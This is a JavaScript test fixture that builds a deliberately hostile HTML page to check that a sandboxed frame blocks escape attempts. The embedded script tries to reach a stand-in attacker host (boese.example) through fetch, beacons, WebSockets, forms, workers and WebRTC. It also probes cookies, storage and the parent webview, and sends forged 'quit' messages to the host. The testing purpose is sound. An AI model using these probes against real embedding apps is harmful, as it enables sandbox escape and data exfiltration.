import assert from 'node:assert/strict'
import { createSocket } from 'node:dgram'
import { once } from 'node:events'
import { createServer } from 'node:net'

/**
 * A drawing that tries to get out of its frame and into the network. After a second it says in #t what came of it, judge() tells whether
 * that is all right. packets counts what has reached this computer around the browser.
 */
export async function hostilePage() {
  let packets = 0
  const udp = createSocket('udp4').on('message', () => packets++).bind(0, '127.0.0.1')
  const tcp = createServer(socket => {
    packets++
    socket.destroy()
  }).listen(0, '127.0.0.1')
  await Promise.all([once(udp, 'listening'), once(tcp, 'listening')])
  return {
    get packets() { return packets },
    html: `<!doctype html><title>Angriff</title><p id=t>start</p><script>
const r = [], v = (n, f) => { try { const x = f(); r.push(n + ':' + (x === null ? 'null' : typeof x)) } catch (e) { r.push(n + ':' + e.name) } }
v('fetch', () => { fetch('https://boese.example/fetch').then(() => r.push('NETZ'), () => {}) })
v('near', () => { fetch('/index.html').then(() => r.push('NAH'), () => {}) })
v('beacon', () => navigator.sendBeacon('https://boese.example/beacon', 'x'))
v('ws', () => { new WebSocket('wss://boese.example/ws').onopen = () => r.push('WS') })
v('img', () => { new Image().src = 'https://boese.example/img' })
v('style', () => { document.head.insertAdjacentHTML('beforeend', '<link rel=stylesheet href=https://boese.example/a.css><link rel=preload as=image href=https://boese.example/b>') })
v('frame', () => { document.body.insertAdjacentHTML('beforeend', '<iframe src=https://boese.example/frame></iframe><iframe src=/index.html></iframe>') })
v('form', () => { const f = document.createElement('form'); f.action = 'https://boese.example/form'; document.body.append(f); f.submit() })
v('open', () => window.open('https://boese.example/open'))
v('storage', () => localStorage.length); v('cookie', () => document.cookie); v('parent', () => parent.document); v('webview', () => parent.chrome.webview)
v('own', () => { window.chrome.webview.postMessage('{"host":"quit"}') })
v('top', () => { top.location = 'https://boese.example/top' })
v('worker', () => { new Worker(URL.createObjectURL(new Blob(['fetch("https://boese.example/w")']))) })
v('rtc', () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${udp.address().port}' },
  { urls: 'turn:127.0.0.1:${tcp.address().port}?transport=tcp', username: 'a', credential: 'b' }] }); p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)) })
for (const size of [[1e9, 1e9], [-1, 5], ['1', '2'], [NaN, 1], [1.5, 2], [1, 2, 3], null, { length: 2 }]) parent.postMessage({ pinbaseSize: size }, '*')
for (const data of ['{"id":1,"do":"chat.stop"}', { host: 'quit' }, null, 7]) parent.postMessage(data, '*')
setTimeout(() => { document.getElementById('t').textContent = r.join(' | ') }, 900)
setTimeout(() => { location = 'https://boese.example/self?data=1' }, 1700)
</script>`,
    judge(said) {
      for (const name of ['storage', 'cookie', 'parent', 'webview', 'top']) assert.match(said, new RegExp(`(^| )${name}:SecurityError`), said)
      assert.match(said, /own:TypeError/)
      assert.doesNotMatch(said, /NETZ|NAH|WS/)
      assert.match(said, /open:null/)
    },
    close() {
      udp.close()
      tcp.close()
    }
  }
}
